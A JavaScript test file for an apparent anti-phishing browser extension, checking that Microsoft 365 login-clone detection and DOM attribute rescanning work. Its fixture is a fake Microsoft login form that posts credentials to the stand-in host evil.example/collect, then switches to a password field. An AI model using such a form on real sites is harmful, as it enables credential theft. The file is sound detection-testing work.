import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const root = join(dirname(fileURLToPath(import.meta.url)), "..");
const rules = JSON.parse(
  readFileSync(join(root, "rules/detection-rules.json"), "utf8")
);
const contentSource = readFileSync(join(root, "scripts/content.js"), "utf8");

function extractFunction(source, name) {
  const start = source.indexOf(`function ${name}(`);
  if (start < 0) {
    throw new Error(`missing function ${name}`);
  }
  const open = source.indexOf("{", start);
  let depth = 0;
  for (let i = open; i < source.length; i++) {
    const ch = source[i];
    if (ch === "{") {
      depth++;
    } else if (ch === "}") {
      depth--;
      if (depth === 0) {
        const body = source.slice(start, i + 1);
        return new Function(`${body}\nreturn ${name};`)();
      }
    }
  }
  throw new Error(`unterminated function ${name}`);
}

const isSensitiveAttributeMutation = extractFunction(
  contentSource,
  "isSensitiveAttributeMutation"
);

function scoreLogonPage(pageSource) {
  const requirements = rules.m365_detection_requirements;
  const elements = [
    ...(requirements.primary_elements || []),
    ...(requirements.secondary_elements || []),
  ];
  let primaryFound = 0;
  let totalWeight = 0;
  let totalElements = 0;

  for (const element of elements) {
    let found = false;
    if (element.type === "source_content") {
      found = new RegExp(element.pattern, "i").test(pageSource);
    } else if (element.type === "css_pattern") {
      found = element.patterns.some((pattern) =>
        new RegExp(pattern, "i").test(pageSource)
      );
    }
    if (!found) continue;
    totalElements++;
    totalWeight += element.weight || 1;
    if (element.category === "primary") primaryFound++;
  }

  const thresholds = requirements.detection_thresholds;
  const isM365Page =
    primaryFound > 0
      ? primaryFound >= thresholds.minimum_primary_elements &&
        totalWeight >= thresholds.minimum_total_weight &&
        totalElements >= thresholds.minimum_elements_overall
      : totalWeight >= thresholds.minimum_secondary_only_weight &&
        totalElements >= thresholds.minimum_secondary_only_elements;

  return { isM365Page, primaryFound, totalWeight, totalElements };
}

function postsPasswordOffMicrosoft(pageSource) {
  const hasPassword = /<input\b[^>]*type=["']password["']/i.test(pageSource);
  const actionMatch = pageSource.match(/<form\b[^>]*\baction=["']([^"']+)["']/i);
  const action = actionMatch ? actionMatch[1] : "";
  return (
    hasPassword &&
    action.length > 0 &&
    !action.includes("login.microsoftonline.com")
  );
}

const beforeHtml = `<form id="login" method="post" action="https://evil.example/collect">
  <h1 id="title">Please wait</h1>
  <input id="user" type="email" name="user" />
  <input id="secret" type="text" name="secret" />
  <button type="submit">Continue</button>
</form>`;

const afterHtml = beforeHtml
  .replace('name="user"', 'name="loginfmt"')
  .replace('type="text"', 'type="password"');

test("credential attributes arm a Microsoft login clone that the initial scan misses", () => {
  const before = scoreLogonPage(beforeHtml);
  const after = scoreLogonPage(afterHtml);

  assert.equal(before.isM365Page, false);
  assert.equal(postsPasswordOffMicrosoft(beforeHtml), false);

  assert.equal(after.isM365Page, true);
  assert.equal(postsPasswordOffMicrosoft(afterHtml), true);
  assert.ok(after.primaryFound >= 1);
  assert.ok(after.totalWeight >= 4);
  assert.ok(after.totalElements >= 3);
});

test("only credential-related attribute edits request another scan", () => {
  for (const attributeName of [
    "type",
    "name",
    "id",
    "action",
    "formaction",
    "form",
    "placeholder",
  ]) {
    assert.equal(
      isSensitiveAttributeMutation({ type: "attributes", attributeName }),
      true,
      attributeName
    );
  }

  for (const attributeName of ["class", "style", "value", "src", "href", "data-id"]) {
    assert.equal(
      isSensitiveAttributeMutation({ type: "attributes", attributeName }),
      false,
      attributeName
    );
  }

  assert.equal(
    isSensitiveAttributeMutation({
      type: "attributes",
      attributeName: "TYPE",
    }),
    true
  );
  assert.equal(isSensitiveAttributeMutation({ type: "childList", addedNodes: [] }), false);
  assert.equal(isSensitiveAttributeMutation(null), false);
});

test("the DOM monitor observes those attributes and rescans on them", () => {
  const start = contentSource.indexOf("function setupDOMMonitoring");
  const end = contentSource.indexOf("function stopDOMMonitoring");
  const monitorSource = contentSource.slice(start, end);

  assert.match(monitorSource, /isSensitiveAttributeMutation\(mutation\)/);
  assert.match(monitorSource, /attributes:\s*true/);
  assert.match(monitorSource, /attributeFilter:\s*\[/);
  for (const attributeName of [
    "type",
    "name",
    "id",
    "action",
    "formaction",
    "form",
    "placeholder",
  ]) {
    assert.match(monitorSource, new RegExp(`"${attributeName}"`));
  }
  assert.doesNotMatch(monitorSource, /attributes:\s*false/);
});
